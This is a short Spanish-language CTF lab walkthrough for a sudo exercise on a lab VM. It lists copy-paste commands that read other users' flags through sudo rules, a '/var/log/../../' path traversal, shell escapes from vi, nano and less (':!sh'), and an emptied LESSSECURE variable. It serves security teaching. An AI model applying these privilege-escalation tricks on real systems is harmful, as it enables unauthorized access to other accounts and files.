# B1 - Sudo

En GitHub, cada bloque tiene un botón de copiar arriba a la derecha.
En la terminal de Kali pegá con **Ctrl+Shift+V** y apretá Enter.

> Todo esto necesita la VM levantada (`10.168.192.7`). No hay nada precalculable offline.

---

## 1. Sudo 101

```bash
ssh -p 2262 -i ~/Downloads/alice_ecdsa alice@10.168.192.7
sudo -l
# User alice may run: (bob) NOSETENV: NOPASSWD: /home/bob/reveal_bob_flag
sudo -u bob /home/bob/reveal_bob_flag
```

---

## 2. Meow

```bash
chmod 0600 charlie_ecdsa
ssh -p 2262 -i charlie_ecdsa charlie@10.168.192.7
sudo -l
# (darleen) NOSETENV: NOPASSWD: /bin/cat /home/darleen/darleen_flag  (y otros: ls, stat, sha1sum, /var/log/*)
sudo -u darleen /bin/cat /home/darleen/darleen_flag
```

---

## 3. Path Traversal

Con permiso para `cat /var/log/*`, usar `..` para salir del directorio:

```bash
sudo -u darleen /bin/cat /var/log/../../home/darleen/Downloads/darleen_flag2
```

---

## 4. Shell Escape

```bash
chmod 0600 finn_ecdsa
ssh -p 2262 -i finn_ecdsa finn@10.168.192.7
sudo -l
# (gaia) NOSETENV: NOPASSWD: /usr/bin/less|vi|nano /home/gaia/hacker_manifest
```

Con `vi`:
```bash
sudo -u gaia /usr/bin/vi /home/gaia/hacker_manifest
```
Presionar `Esc` y escribir `:!sh`, después:
```bash
cd /home/gaia
chmod 0600 gaia_flag
cat gaia_flag
```

Con `nano`: Ctrl+R, Ctrl+X para ejecutar comandos. Con `less`: `!` para ejecutar comandos.

---

## 5. Env

```bash
chmod 0600 mallory_ecdsa
ssh -p 2262 -i mallory_ecdsa mallory@10.168.192.7
sudo -u eve env
# LESSSECURE=1

LESSSECURE= sudo -u eve env
# ahora aparece LESSSECURE= (vacío)

LESSSECURE= sudo -u eve less /home/eve/fun
# dentro de less: :e /home/eve/eve_flag
```
